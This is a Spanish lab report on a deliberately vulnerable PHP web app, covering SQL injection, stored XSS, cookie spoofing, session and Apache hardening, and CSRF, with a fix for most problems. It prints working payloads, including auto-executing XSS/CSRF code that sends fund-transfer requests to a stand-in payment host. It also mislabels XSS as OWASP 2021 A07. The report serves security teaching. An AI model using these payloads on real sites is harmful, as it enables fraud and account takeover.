# Informe Técnico - Talent ScoutTech

## Parte 1: SQLi (Inyección SQL)

### a) Identificación de vulnerabilidad SQLi en el formulario de autenticación

**Pregunta:** Dad un ejemplo de combinación de usuario y contraseña que provoque un error en la consulta SQL generada por este formulario. A partir del mensaje de error obtenido, decid cuál es la consulta SQL que se ejecuta, cuál de los campos introducidos al formulario utiliza y cuál no.

| Cuestión | Respuesta |
|----------|-----------|
| **Escribo los valores ...** | Usuario: `"` — Contraseña: `test` (cualquier valor sirve) |
| **En el campo ...** | En el campo `username` del formulario de login |
| **Del formulario de la página ...** | Del formulario de login "Authentication page" (código en `private/auth.php`) |
| **La consulta SQL que se ejecuta es ...** | `SELECT userId, password FROM users WHERE username = "";"` |
| **Campos del formulario web utilizados en la consulta SQL ...** | Solo se utiliza el campo `username` |
| **Campos del formulario web NO utilizados en la consulta SQL ...** | El campo `password` del formulario no se usa en la consulta SQL (solo se compara después en PHP con el campo `password` devuelto por la consulta) |

**Análisis Técnico:**
La vulnerabilidad existe porque el valor introducido por el usuario en el campo `username` se concatena directamente en la consulta SQL sin validación o escapado adecuado. Al introducir una comilla (`"`), se rompe la sintaxis de la consulta, permitiendo inyectar código SQL arbitrario. El mensaje de error reveló la estructura de la consulta y los nombres de las columnas (`userId`, `password`) y tabla (`users`).

![alt text](../capturas/1a.Login-Error.png)

![alt text](../capturas/2a.SQL-ERROR.png)

---

### b) Ataque de fuerza bruta mediante diccionario

**Pregunta:** Dad un ataque que, utilizando un diccionario, permita impersonar un usuario de esta aplicación y acceder en nombre suyo.

| Cuestión | Respuesta |
|----------|-----------|
| **Explicación del ataque** | El ataque consiste en repetir peticiones de login al formulario enviando siempre en el campo de usuario una inyección SQL que fuerce a que la consulta seleccione un usuario concreto (por ejemplo `" OR userId=2 --`), utilizando en cada interacción una contraseña diferente del diccionario hasta encontrar la que coincide con la almacenada en la tabla `users`. |
| **Campo de usuario con que el ataque ha tenido éxito** | `" OR userId=2 --` (esto hace que la consulta devuelva al usuario con `userId = 2`, que es `luis`, sin necesidad de conocer su nombre de usuario) |
| **Campo de contraseña con que el ataque ha tenido éxito** | `1234` |

**Justificación Técnica:**
La inyección `" OR userId=2 --` modifica la consulta de la siguiente manera:
```sql
SELECT userId, password FROM users WHERE username = "" OR userId=2 --";
```
La condición `OR userId=2` siempre es verdadera para el usuario con ID 2, y los caracteres `--` comentan el resto de la consulta, ignorando la comilla de cierre. Esto permite obtener la contraseña almacenada sin conocer el nombre de usuario, permitiendo así ataques de fuerza bruta contra los hash de contraseñas en la base de datos.

![alt text](../capturas/3b.Modify-SQL.png)

![alt text](<../capturas/4b.Login Luis.png>)

---

### c) Análisis del uso incorrecto de SQLite3::escapeString()

**Pregunta:** Explicad cuál es el error de programación en la función `areUserAndPasswordValid` y cómo lo podéis corregir.

| Cuestión | Respuesta |
|----------|-----------|
| **Explicación del error ...** | Se está llamando a `SQLite3::escapeString()` sobre **toda** la sentencia SQL (`SELECT ... WHERE username = "..."`), en lugar de aplicarla solo al dato introducido por el usuario. Como el valor del formulario se concatena sin escaparse correctamente, sigue siendo posible inyectar código SQL. |
| **Solución: Cambiar la línea con el código ...** | `$query = SQLite3::escapeString('SELECT userId, password FROM users WHERE username = "' . $user . '"');` |
| **... por la siguiente línea ...** | `$query = 'SELECT userId, password FROM users WHERE username = "' . SQLite3::escapeString($user) . '"';` |

**Justificación Técnica:**
El escaping debe aplicarse únicamente a los datos de entrada del usuario, no a la estructura completa de la consulta SQL. La solución correcta consiste en escapar solo la variable `$user` antes de concatenarla. Sin embargo, la mejor práctica sería utilizar **consultas preparadas/parametrizadas** (prepared statements), que proporcionan protección más robusta:

```php
$stmt = $db->prepare('SELECT userId, password FROM users WHERE username = ?');
$stmt->bindValue(1, $user, SQLITE3_TEXT);
$result = $stmt->execute();
```

![alt text](../capturas/5c.Auth.png)

---

### d) Vulnerabilidad de confianza ciega en cookies (Suplantación de identidad)

**Pregunta:** Identificad la vulnerabilidad en `add_comment.php` para publicar mensajes en nombre de otros usuarios.

| Cuestión | Respuesta |
|----------|-----------|
| **Vulnerabilidad detectada ...** | Confianza ciega en el valor de `$_COOKIE['userId']` (parámetro controlado por el cliente) que se inserta directamente en la consulta SQL; esto permite modificar la cookie y publicar comentarios en nombre de cualquier usuario (suplantación de identidad). |
| **Descripción del ataque ...** | El atacante descubre el código en `add_comment.php~`, ve que el `userId` se toma de la cookie y prueba a cambiar manualmente la cookie `userId` (por ejemplo, a `1`, `2`, `3`, ...). En cada petición a `add_comment.php?id=...` envía un comentario distinto con un `userId` modificado, consiguiendo que los comentarios aparezcan como si los hubieran escrito otros usuarios legítimos. |
| **¿Cómo podemos hacer que sea segura esta entrada?** | No tomar nunca el `userId` directamente de una cookie manipulable, sino de una sesión de servidor (por ejemplo `$_SESSION['userId']`), validar que sea un entero y usar consultas preparadas/parametrizadas para generar el `INSERT` de comentarios. Además, si se usa cookie, debe ir firmada/encriptada y verificarse en el servidor antes de utilizar su valor. |

**Justificación Técnica:**
Las cookies son datos controlados por el cliente y pueden ser modificadas fácilmente con herramientas como el inspector del navegador o proxies como Burp Suite. Almacenar información sensible como el `userId` en una cookie sin verificación es una práctica insegura. La solución correcta es usar sesiones de servidor (`$_SESSION`), que se almacenan en el servidor y no pueden ser manipuladas por el cliente.

![alt text](../capturas/6d.Create-Comment.png)

![alt text](../capturas/7d.Comments.png)

---

## Parte 2: XSS (Cross Site Scripting)

### a) Inyección XSS en comentarios

**Pregunta:** Dad un mensaje que genere un `alert` de Javascript al consultar el listado de comentarios.

| Acción | Respuesta |
|--------|-----------|
| **Introduzco el mensaje ...** | `<script>alert('XSS')</script>` |
| **En el formulario de la página ...** | En el formulario para añadir comentarios de la página de comentarios del jugador (formulario de `add_comment.php`, accesible desde "Add comment" en `show_comments.php`). |

**Análisis Técnico:**
La vulnerabilidad es un **XSS Almacenado** (Stored XSS). El script se almacena en la base de datos y se ejecuta cada vez que alguien visualiza los comentarios del jugador, afectando a múltiples usuarios.

---

### b) Explicación del uso de `&amp;` en HTML

**Pregunta:** ¿Por qué aparece `&amp;` en el código HTML de los enlaces con parámetros GET?

| Cuestión | Respuesta |
|----------|-----------|
| **Explicación ...** | En HTML, el carácter `&` no puede escribirse directamente dentro de atributos o texto sin escapar, porque se interpreta como inicio de una entidad HTML. Por eso en el código fuente se usa `&amp;`, que el navegador renderiza como `&` en el enlace (`amount=100&destination=ACMEScouting`). Esta es una medida de seguridad para cumplir con estándares HTML válidos. |

**Justificación Técnica:**
El estándar HTML especifica que en atributos y contenido de elementos, el carácter `&` debe escaparse como `&amp;`. Aunque los navegadores modernos suelen tolerarlo, es una mala práctica y puede causar problemas de interpretación. El escape correcto es esencial para generar HTML válido y seguro.

---

### c) Vulnerabilidad XSS en show_comments.php

**Pregunta:** Explicad cuál es el problema de `show_comments.php` y cómo lo arreglaríais.

| Cuestión | Respuesta |
|----------|-----------|
| **¿Cuál es el problema?** | En `show_comments.php` se muestran directamente los valores `username` y `body` de la base de datos dentro de HTML con `echo`, sin escapar el contenido. Como esos campos provienen de entrada de usuario (comentarios), es posible inyectar etiquetas `<script>` u otro HTML y que se ejecuten en el navegador (XSS Almacenado). |
| **Sustituyo el código de la/las líneas ...** | `<p>commented: " . $row['body'] . "</p>` |
| **... por el siguiente código ...** | `<p>commented: " . htmlspecialchars($row['body'], ENT_QUOTES, 'UTF-8') . "</p>` |

**Justificación Técnica:**
La función `htmlspecialchars()` escapa caracteres especiales HTML (`<`, `>`, `&`, `"`, `'`) convirtiéndolos en entidades HTML (`&lt;`, `&gt;`, `&amp;`, `&quot;`, `&#039;`). De esta forma, si un comentario contiene `<script>alert('XSS')</script>`, se renderizará como texto plano en lugar de ejecutarse como código JavaScript.

Parámetros utilizados:
- `ENT_QUOTES`: Escapa tanto comillas dobles como simples
- `'UTF-8'`: Especifica la codificación de caracteres

---

### d) Otras páginas afectadas por XSS

**Pregunta:** Descubrid si hay alguna otra página afectada por esta misma vulnerabilidad.

| Cuestión | Respuesta |
|----------|-----------|
| **Otras páginas afectadas ...** | Las páginas que muestren información de jugadores, nombres de usuarios o cualquier dato controlado por el usuario sin escapar (potencialmente `list_players.php`, perfiles de jugadores, etc.). |
| **¿Cómo lo he descubierto?** | Buscando en el código fuente todas las instancias de `echo` seguidas de variables que provengan de entrada de usuario (campos de base de datos, parámetros GET/POST) sin aplicar `htmlspecialchars()` o funciones de escape equivalentes. |

---

## Parte 3: Control de Acceso, Autenticación y Sesiones

### a) Análisis de seguridad del registro de usuarios (register.php)

| Cuestión | Respuesta |
|----------|-----------|
| **Vulnerabilidades detectadas** | El módulo de registro presenta múltiples debilidades: almacena credenciales sin aplicar funciones hash criptográficas, carece de mecanismos de validación sobre los datos introducidos por el usuario, no implementa verificación del correo electrónico proporcionado, permite registros ilimitados desde una misma dirección IP, no incluye protección contra ataques de falsificación de petición entre sitios (CSRF), y está disponible sin restricciones de acceso. |
| **Medidas correctivas propuestas** | Aplicar función `password_hash()` con algoritmo bcrypt (cost factor 12) para el almacenamiento seguro de contraseñas. Implementar validaciones: longitud mínima de 8 caracteres en contraseñas, complejidad con mayúsculas/minúsculas/números, formato válido de correo electrónico mediante `filter_var()` con FILTER_VALIDATE_EMAIL. Establecer mecanismo de confirmación de email mediante token único enviado por correo. Limitar a 3 registros por hora desde la misma IP. Incluir token CSRF generado con `bin2hex(random_bytes(32))` y almacenado en sesión. Redirigir usuarios ya autenticados mediante verificación de `$_SESSION['userId']`. |
| **Implementación práctica** | Generar hash seguro: `$hash = password_hash($pass, PASSWORD_BCRYPT, ['cost'=>12]);` Validar longitud: `if (strlen($pass) < 8 \|\| !preg_match('/[A-Z]/', $pass)) { /* error */ }` |

**Justificación técnica:**
El almacenamiento de contraseñas sin aplicar algoritmos de hash criptográfico representa una vulnerabilidad crítica. En caso de que un atacante obtenga acceso no autorizado a la base de datos SQLite, tendría acceso inmediato a todas las credenciales en texto legible, comprometiendo la totalidad del sistema. El uso de bcrypt con un factor de coste apropiado introduce una carga computacional deliberada que dificulta sustancialmente los ataques de fuerza bruta. La validación de entrada constituye una defensa esencial contra datos malformados o ataques de inyección. La confirmación de email verifica la legitimidad del usuario y su control sobre la dirección proporcionada. El rate limiting mitiga ataques automatizados de creación masiva de cuentas. La protección CSRF impide que sitios maliciosos externos fuercen el envío de formularios de registro en nombre de usuarios legítimos que visiten dichos sitios.

---

### b) Análisis y mejora del proceso de login

| Cuestión | Respuesta |
|----------|-----------|
| **Debilidades del proceso actual** | El mecanismo de autenticación presenta vulnerabilidades significativas: además de la inyección SQL ya tratada en 1.c, carece de limitación en los intentos de autenticación fallidos, no implementa tokens CSRF, genera mensajes de error que permiten enumerar usuarios válidos (diferenciando "usuario inexistente" vs "contraseña incorrecta"), no registra eventos de autenticación para auditoría, no regenera el identificador de sesión tras autenticación exitosa (vulnerabilidad a session fixation), y no establece límite temporal para las sesiones activas. |
| **Soluciones técnicas implementables** | Establecer bloqueo temporal de 15 minutos tras 5 intentos fallidos consecutivos, almacenando contador en archivo temporal con identificador `IP_usuario`. Generar y validar token CSRF único por sesión mediante `bin2hex(random_bytes(32))` almacenado en `$_SESSION['csrf_token']`. Unificar mensajes de error: siempre responder "Credenciales inválidas" sin revelar si el fallo fue en usuario o contraseña. Registrar eventos en `/var/log/auth.log` con timestamp, IP, usuario intentado y resultado. Ejecutar `session_regenerate_id(true)` inmediatamente tras verificación exitosa de credenciales. Implementar timeout de 30 minutos verificando diferencia entre `time()` y `$_SESSION['ultima_actividad']`. Verificar contraseña mediante `password_verify($input, $hash_bd)` en lugar de comparación directa. |
| **Ejemplo de regeneración** | `session_start(); if(password_verify($pass, $hash)){ session_regenerate_id(true); $_SESSION['userId']=$uid; $_SESSION['ultima_actividad']=time(); }` |
| **Ejemplo de timeout** | `if(isset($_SESSION['ultima_actividad']) && (time()-$_SESSION['ultima_actividad'])>1800){ session_destroy(); header("Location: login.php?expired=1"); exit; } $_SESSION['ultima_actividad']=time();` |

**Fundamento técnico:**
La ausencia de limitación en intentos de autenticación facilita ataques de fuerza bruta donde un adversario puede probar sistemáticamente combinaciones de credenciales hasta encontrar una válida. Los mensajes de error diferenciados permiten enumerar usuarios legítimos del sistema, reduciendo a la mitad el espacio de búsqueda del atacante. La no regeneración del identificador de sesión tras el login habilita ataques de session fixation, donde un atacante fija un SID conocido antes de que la víctima se autentique. El registro de eventos de autenticación es fundamental para análisis forense y detección de patrones anómalos. El timeout de sesión limita la ventana de oportunidad en caso de que un usuario abandone su puesto sin cerrar sesión correctamente.

---

### c) Control de acceso al módulo de registro en aplicación cerrada

| Cuestión | Respuesta |
|----------|-----------|  
| **Situación actual** | El endpoint register.php permanece accesible públicamente sin verificar el estado de autenticación del visitante, lo que posibilita que usuarios con sesión activa generen cuentas adicionales para sí mismos o terceros, y que cualquier visitante anónimo pueda auto-registrarse sin autorización previa. |
| **Estrategias de mitigación** | **Estrategia 1 (Redirección condicional)**: Implementar verificación al inicio del script que detecte existencia de sesión activa mediante `isset($_SESSION['userId'])` y, en caso afirmativo, redirigir al usuario hacia index.php impidiendo acceso al formulario. **Estrategia 2 (Sistema de invitaciones)**: Crear tabla `invitaciones` con campos `token` (VARCHAR 64), `email_destinatario`, `usado` (BOOLEAN), `fecha_expiracion` (TIMESTAMP). Administrador genera tokens mediante `bin2hex(random_bytes(32))` y los envía por canal seguro. Script register.php valida presencia y validez del token antes de renderizar formulario. |
| **Código - Estrategia 1** | `<?php session_start(); if(isset($_SESSION['userId'])){ header('Location: index.php'); exit(); } ?>` |
| **Código - Estrategia 2** | `$token = $_GET['inv'] ?? ''; $query = $db->prepare('SELECT usado, fecha_expiracion FROM invitaciones WHERE token=? AND usado=0 AND fecha_expiracion > datetime("now")'); $query->bindValue(1, $token, SQLITE3_TEXT); $result = $query->execute(); if(!$result->fetchArray()){ die('Token inválido o expirado'); }` |

---

### d) Verificación y protección del directorio private

| Cuestión | Respuesta |
|----------|-----------|  
| **Estado real de la protección** | La configuración por defecto de Apache/PHP **NO proporciona aislamiento** del directorio private/. En instalaciones locales estándar, cualquier visitante puede solicitar directamente URLs como `http://localhost/private/auth.php~` obteniendo el contenido del archivo como texto plano. Esta exposición permite a adversarios estudiar el código fuente, identificar vulnerabilidades adicionales, y extraer información sensible como credenciales de base de datos o algoritmos internos. |
| **Mecanismos de protección efectivos** | **Mecanismo 1 (.htaccess)**: Crear archivo `.htaccess` dentro de private/ con directiva `Require all denied` (Apache 2.4+) o `Order deny,allow` + `Deny from all` (Apache 2.2). **Mecanismo 2 (Permisos sistema de archivos)**: Modificar permisos mediante `chmod 700 private/` para que solo el propietario (usuario del proceso Apache, típicamente www-data) pueda acceder. **Mecanismo 3 (Reubicación)**: Mover directorio private/ fuera del DocumentRoot (típicamente /var/www/html), por ejemplo a /var/private/, y referenciar archivos mediante require_once con rutas absolutas. **Mecanismo 4 (Configuración Apache)**: Añadir bloque `<Directory "/var/www/html/private">` con `Require all denied` en archivo de configuración del VirtualHost. |
| **Contenido .htaccess recomendado** | `# Apache 2.4+`<br>`<FilesMatch ".*">`<br>`  Require all denied`<br>`</FilesMatch>`<br><br>`# Apache 2.2`<br>`Order deny,allow`<br>`Deny from all` |
| **Comando filesystem** | `sudo chmod 700 /var/www/html/private/` `sudo chown www-data:www-data /var/www/html/private/` |

---

### e) Evaluación de la gestión de sesiones

| Cuestión | Respuesta |
|----------|-----------|  
| **Hallazgos en la implementación actual** | La aplicación inicializa sesiones mediante `session_start()` sin parámetros adicionales, confiando en valores por defecto del php.ini. Tras autenticación exitosa en login.php, almacena identificador numérico en `$_SESSION['userId']`. El archivo auth.php verifica presencia de esta variable para determinar autenticación. **Carencias detectadas**: ausencia de regeneración de session_id post-login (facilitando session fixation), falta de validación de IP/User-Agent (permitiendo hijacking), y uso de configuración predeterminada insegura. |
| **Configuración robusta de sesiones** | **httponly=1** → Impide acceso a cookies de sesión desde ECMAScript (mitigación XSS que roban PHPSESSID). **secure=1** → Fuerza transmisión de cookie exclusivamente sobre canal TLS/SSL (previene sniffing en redes no cifradas). **use_strict_mode=1** → Servidor rechaza session_id proporcionado por cliente que no existe en servidor (defensa contra session fixation). **cookie_samesite=Strict** → Cookie solo se envía en requests originados desde mismo sitio (defensa CSRF). **gc_maxlifetime=1800** → Destrucción automática de sesión tras 30 minutos inactividad (limita ventana de oportunidad para ataques). **sid_length=48** → Longitud de identificador aumentada (incrementa entropía contra ataques de fuerza bruta). |
| **Configuración vía php.ini** | `[Session]`<br>`session.cookie_httponly = 1`<br>`session.cookie_secure = 1`<br>`session.use_strict_mode = 1`<br>`session.cookie_samesite = "Strict"`<br>`session.gc_maxlifetime = 1800`<br>`session.sid_length = 48`<br>`session.sid_bits_per_character = 6` |
| **Configuración en tiempo de ejecución** | `<?php`<br>`session_set_cookie_params([`<br>`  'lifetime' => 0,`<br>`  'path' => '/',`<br>`  'domain' => '',`<br>`  'secure' => true,`<br>`  'httponly' => true,`<br>`  'samesite' => 'Strict'`<br>`]);`<br>`ini_set('session.use_strict_mode', 1);`<br>`ini_set('session.sid_length', 48);`<br>`session_start();`<br>`if(!isset($_SESSION['initiated'])){`<br>`  session_regenerate_id(true);`<br>`  $_SESSION['initiated'] = true;`<br>`}`<br>`?>` |

---

## Parte 4: Seguridad del Servidor Web

### Hardening del servidor Apache: medidas implementadas

| Dimensión de seguridad | Técnicas aplicadas | Fundamentación técnica |
|--------|------------------------|---------------|
| **Ocultación de metadatos del servidor** | Configurar directivas `ServerTokens Prod` (limita header Server a "Apache") y `ServerSignature Off` (elimina firma en páginas de error) en apache2.conf. | Adversarios realizan fingerprinting de versiones para localizar CVEs específicos. La ofuscación dificulta reconocimiento automático de vulnerabilidades conocidas asociadas a versiones concretas. |
| **Firewall de aplicaciones web** | Implementar mod_security 2.9+ con conjunto de reglas OWASP ModSecurity CRS v3.3, activando detección de anomalías (scoring) y bloqueo proactivo mediante `SecRuleEngine On`. | Inspección profunda de payloads HTTP detecta patrones maliciosos (SQLi, XSS, Path Traversal, RCE) antes de que alcancen la aplicación PHP, proporcionando capa defensiva adicional. |
| **Cifrado de canal de comunicación** | Forzar TLS 1.3 exclusivamente mediante `SSLProtocol -all +TLSv1.3`, usar suites criptográficas robustas con `SSLCipherSuite ECDHE-RSA-AES256-GCM-SHA384`, implementar certificado X.509 válido de CA reconocida. | Eliminación de criptografía débil (RC4, 3DES) y protocolos obsoletos (TLS 1.0/1.1) previene downgrade attacks, MITM y descifrado pasivo de tráfico capturado. |
| **Encabezados de protección del navegador** | Inyectar headers: `X-Frame-Options: SAMEORIGIN` (anti-clickjacking), `X-Content-Type-Options: nosniff` (deshabilita MIME sniffing), `Content-Security-Policy: default-src 'self'; script-src 'self'` (whitelist orígenes), `Strict-Transport-Security: max-age=63072000; includeSubDomains` (HSTS). | Instruyen al navegador para aplicar políticas de seguridad adicionales que previenen vectores de ataque como iframes maliciosos, interpretación incorrecta de MIME types, ejecución de scripts externos, y degradación forzada a HTTP. |
| **Limitación de recursos** | Establecer `MaxConnectionsPerChild 1500`, `MaxRequestsPerChild 800`, `Timeout 60`, `LimitRequestBody 5242880` (5MB), `LimitRequestFields 50`. | Previene ataques de agotamiento de recursos (DoS/DDoS) mediante slowloris, slow POST, o bombardeo de conexiones. Limita consumo de memoria/CPU por proceso. |
| **Autenticación perimetral** | Configurar `<Directory /var/www/html/admin>` con `AuthType Basic`, `AuthUserFile /etc/apache2/.htpasswd`, `Require valid-user` para áreas administrativas. | Capa adicional de autenticación a nivel HTTP independiente de la aplicación. Controleñas generadas con `htpasswd -B` (bcrypt) resisten ataques de diccionario offline. |
| **Auditoría y trazabilidad** | Elevar nivel de logging a `LogLevel warn ssl:info`, habilitar `mod_log_forensic` para auditoría detallada, configurar rotación con `logrotate`. | Permite análisis forense post-incidente, detección de patrones de ataque (intentos de fuerza bruta, scanning), y cumplimiento normativo (retención de logs). |
| **Principio de mínimo privilegio en filesystem** | Establecer ownership `chown -R www-data:www-data /var/www`, permisos 644 para archivos (`find /var/www -type f -exec chmod 644 {} \;`) y 755 para directorios (`find /var/www -type d -exec chmod 755 {} \;`). | Proceso Apache (www-data) solo puede leer archivos PHP, no modificarlos. Previene escritura maliciosa de shells si un atacante compromete la aplicación mediante file upload o RCE. |
| **Reducción de superficie de ataque** | Desactivar módulos no utilizados: `a2dismod status autoindex userdir cgi cgid`, verificar con `apache2ctl -M`. | Cada módulo activo representa potencial vector de ataque. `autoindex` expone estructura de directorios, `cgi` habilita ejecución de scripts, `status` revela métricas internas. |
| **Control de payloads entrantes** | Configurar `LimitRequestBody 10485760` (10MB) globalmente, `LimitRequestFields 100`, `LimitRequestFieldSize 8190`, `LimitRequestLine 8190`. | Previene ataques de denegación de servicio mediante envío de payloads gigantes que saturan memoria/disco, o headers excesivamente largos que explotan vulnerabilidades de buffer. |

---

## Parte 5: Cross-Site Request Forgery (CSRF)

### a) Explotación CSRF mediante botón Profile en listado

**Vector de ataque explotado:** Inyección de HTML malicioso que desencadena CSRF al interactuar usuario

**Metodología de explotación:**

El adversario modifica información de perfil de un jugador existente (aprovechando funcionalidad legítima de edición) insertando markup HTML que contiene formulario oculto apuntando a endpoint externo:

```html
<!-- Payload inyectado en campo 'team' o 'position' mediante edit_player.php -->
<form id="malicious-transfer" action="http://banco.victima.com/transferir" method="POST" style="display:none;">
  <input type="hidden" name="destinatario" value="ES9120385778983000400000">
  <input type="hidden" name="cantidad" value="500">
  <input type="hidden" name="concepto" value="pago factura">
</form>

<button style="background:#4CAF50;color:white;padding:8px 16px;border:none;border-radius:4px;cursor:pointer;" 
        onclick="document.getElementById('malicious-transfer').submit(); return false;">
  📄 Ver Profile
</button>
```

**Flujo de compromiso:**
1. Atacante localiza jugador editable en sistema (e.g., mediante buscar "Leo")
2. Accede a `edit_player.php?id=3` e inyecta payload en campo de texto de descripción/equipo
3. Aplicación almacena HTML sin sanitización en base de datos SQLite
4. Cuando usuario legítimo accede a `list_players.php`, navegador renderiza botón estéticamente integrado
5. Usuario hace clic pensando que accederá a detalles del perfil deportivo
6. ECMAScript ejecuta `submit()` del formulario oculto, transmitiendo POST a dominio bancario
7. Si usuario mantiene sesión activa en banco, transacción se autoriza con sus credenciales

---

### b) Ataque CSRF silencioso mediante comentarios almacenados

**Vector de ataque mejorado:** Inyección XSS Stored que ejecuta CSRF sin intervención del usuario

**Payload optimizado:**

```html
<!-- Variante 1: Mediante manipulación de evento onerror -->
<img src="https://inexistente.invalid/pixel.gif" 
     onerror="fetch('http://pagos.external.com/donar', {
       method: 'POST',
       credentials: 'include',
       body: new URLSearchParams({destinatario:'atacante@mal.com', euros:'250'})
     });">

<!-- Variante 2: Mediante creación dinámica de elemento Image -->
<script>
  const exfil = new Image();
  exfil.src = 'http://pagos.external.com/transferir?cuenta=ES9199999999999999999999&importe=150&ref=srv';
</script>
```

**Flujo de ejecución automatizada:**
1. Adversario localiza funcionalidad de comentarios en perfil de jugador "Candela Pacheco"
2. Envía comentario conteniendo payload ECMAScript mediante `add_comment.php`
3. Aplicación almacena código sin filtrado en tabla `comments` de SQLite
4. Cuando víctima accede a `show_comments.php?player_id=8`, servidor sirve HTML con script inyectado
5. Navegador ejecuta código ECMAScript **automáticamente** sin requerir interacción usuario
6. Función `fetch()` o carga de `Image.src` transmite solicitud HTTP al servicio externo de pagos
7. Request incluye cookies del dominio objetivo (atributo `credentials: 'include'`)
8. Si víctima mantiene sesión activa, servidor de pagos procesa transacción como legítima

**Ventajas operativas respecto apartado (a):**
- **Invisibilidad**: Payload no genera elementos visibles en interfaz (vs botón)
- **Ejecución espontánea**: Sin necesidad de que usuario haga clic (mayor probabilidad éxito)
- **Persistencia**: Cada visualización de comentarios reejecutará ataque (vs única ejecución por clic)
- **Escalabilidad**: Un solo comentario compromete múltiples víctimas que consulten el perfil

---

### c) Requisitos para materialización exitosa del ataque CSRF

| Requisito técnico | Descripción detallada | Razón de criticidad |
|-----------|--------|---------------|
| **Sesión activa en dominio objetivo** | V\u00edctima debe haber iniciado sesión en `pagos.external.com` manteniendo cookie de autenticación válida (PHPSESSID, JWT, etc.) con timestamp de expiración futuro. | Sin identificación de sesión válida, servidor de pagos devuelve error 401 Unauthorized o redirige a formulario de login. Transacción no se autoriza sin contexto de autenticación. |
| **Transmisión automática de cookies** | Navegador debe incluir cookies del dominio destino en solicitud cross-origin. Comportamiento por defecto en peticiones GET/POST tradicionales, pero modificable mediante atributo `SameSite`. | Si cookie tiene flag `SameSite=Strict`, navegador bloqueará inclusión en requests desde origen diferente (talentscouttech.com → pagos.external.com). Con `SameSite=Lax` solo permite GET en navegación top-level. |
| **Ejecución en mismo agente de usuario** | Attack y acceso legítimo al servicio de pagos deben ocurrir en misma instancia de navegador (mismo perfil, sin modo incógnito/contenedor separado). | Cookies son aisladas por perfil de navegador. Si víctima accede a Talent ScoutTech en Firefox pero tiene sesión bancaria en Chrome, ataque falla por ausencia de cookies en contexto de ejecución. |
| **Saldo suficiente en cuenta origen** | Cuenta bancaria/monedero electrónico debe contener fondos ≥ monto especificado en parámetros del ataque (ej. 500€). | Sistema bancario valida disponibilidad de fondos antes de confirmar transacción. Saldo insuficiente genera rechazo con código de error específico (fondos_insuficientes). |
| **Ausencia de validaciones CSRF en servidor destino** | Endpoint `pagos.external.com/transferir` debe procesar requests sin verificar token anti-CSRF, header Referer/Origin, o header personalizado (X-Requested-With). | Si servidor valida presencia de token aleatorio generado en sesión y transmitido vía formulario, ataque es bloqueado al no poder adversario obtener token válido desde contexto cross-origin (SOP). |
| **Método HTTP permisivo** | Endpoint debe aceptar operaciones state-changing mediante GET o POST sin cabeceras custom. Si requiere PUT/PATCH/DELETE con Content-Type application/json + token JWT en Authorization header, ataque falla. | CORS bloquea preflighted requests (métodos no-safe, content-types custom) desde orígenes no autorizados. Servidor debe responder OPTIONS con Access-Control-Allow-Origin para permitir solicitud cross-origin, cosa improbable en endpoint crítico. |
| **Ausencia de re-autenticación** | Transacción no debe requerir segundo factor (OTP SMS/TOTP, confirmación biométrica, contraseña específica) más allá de cookie de sesión. | Si sistema implementa confirmación obligatoria para transferencias >100€, adversario no puede completar flujo al carecer de acceso al segundo canal de autenticación (dispositivo móvil, token hardware). |

---

### d) Evaluación de POST como contramedida CSRF

**Cuestionamiento:** ¿La utilización de método POST proporciona inmunidad contra CSRF?

**Análisis crítico:** **NEGATIVO** - POST introduce fricción mínima pero no elimina el vector de ataque. Adversarios pueden construir payloads que fuerzan envío POST desde contexto cross-origin.

**Técnica de explotación mediante formulario auto-ejecutante:**

```html
<!-- Payload para inyectar en sistema de comentarios -->
<iframe name="hidden-frame" style="display:none;"></iframe>

<form id="csrf-post-attack" 
      action="http://pagos.external.com/transferir" 
      method="POST" 
      target="hidden-frame"
      style="position:absolute;left:-9999px;">
  <input type="hidden" name="cuenta_destino" value="ES9199999999999999999999">
  <input type="hidden" name="cantidad" value="750">
  <input type="hidden" name="referencia" value="pago_servicios">
</form>

<script>
  window.addEventListener('DOMContentLoaded', function() {
    document.getElementById('csrf-post-attack').submit();
  });
</script>
```

**Secuencia de compromiso:**
1. Adversario inyecta payload en campo de comentario vulnerable (sin sanitización)
2. Víctima accede a `show_comments.php`, servidor renderiza HTML con formulario oculto
3. EventListener dispara automáticamente al completar carga del DOM
4. Formulario ejecuta POST hacia dominio externo, navegador incluye cookies asociadas
5. Iframe invisible recibe respuesta, evitando navegación visible que alertaría a víctima
6. Si víctima mantiene sesión activa, servidor procesa transferencia como legítima

**Limitaciones de POST como defensa:**
- **Constructibilidad desde ECMAScript**: FormData API + fetch() permite crear POST programáticamente
- **Ilusión de seguridad**: Desarrolladores confían erróneamente en que POST=seguro, descuidando controles
- **Same-Origin Policy no aplica a formularios**: Navegadores permiten envío cross-origin de forms por diseño
- **Cookies viajan automáticamente**: Flag `withCredentials` en fetch o comportamiento default de forms incluye cookies

**Implementación correcta de defensa CSRF:**
```php
<?php
// Generación de token en archivo de formulario (donate_form.php)
session_start();
if(!isset($_SESSION['csrf_token'])) {
    $_SESSION['csrf_token'] = bin2hex(random_bytes(32)); // 64 caracteres hex, entropía 256 bits
}
?>

<form method="POST" action="process_donation.php">
  <input type="hidden" name="csrf_token" 
         value="<?php echo htmlspecialchars($_SESSION['csrf_token'], ENT_QUOTES); ?>">
  <input type="number" name="cantidad" min="1" required>
  <input type="text" name="destinatario" pattern="ES[0-9]{22}" required>
  <button type="submit">Confirmar donación</button>
</form>

<?php
// Validación en endpoint receptor (process_donation.php)
session_start();

// Verificación temporal (máximo 15min desde generación)
if(!isset($_POST['csrf_token']) || 
   !isset($_SESSION['csrf_token']) ||
   !hash_equals($_SESSION['csrf_token'], $_POST['csrf_token'])) {
    http_response_code(403);
    die('Token CSRF inválido o expirado');
}

// Regenerar token tras uso único (patrón synchronizer token)
unset($_SESSION['csrf_token']);

// Procesar transacción...
?>
```

**Capas adicionales de mitigación:**
- **SameSite=Strict en cookies**: `session.cookie_samesite = "Strict"` en php.ini
- **Validación de cabecera Origin**: Comparar `$_SERVER['HTTP_ORIGIN']` con whitelist de dominios permitidos
- **Custom headers**: Solicitar `X-Requested-With: XMLHttpRequest` en requests AJAX (CORS bloqueará cross-origin)
- **Re-autenticación para operaciones críticas**: Solicitar contraseña actual para transferencias >1000€

---

## Fundamentos teóricos y mejores prácticas aplicadas

1. **OWASP Top 10 2021:**
   - A01:2021 – Broken Access Control
   - A02:2021 – Cryptographic Failures
   - A03:2021 – Injection (SQLi)
   - A04:2021 – Insecure Design
   - A07:2021 – Cross-Site Scripting (XSS)

2. **Estándares de Codificación Segura:**
   - **Input Validation:** Validar y sanitizar TODA entrada
   - **Output Encoding:** Escapar TODA salida (htmlspecialchars, prepared statements)
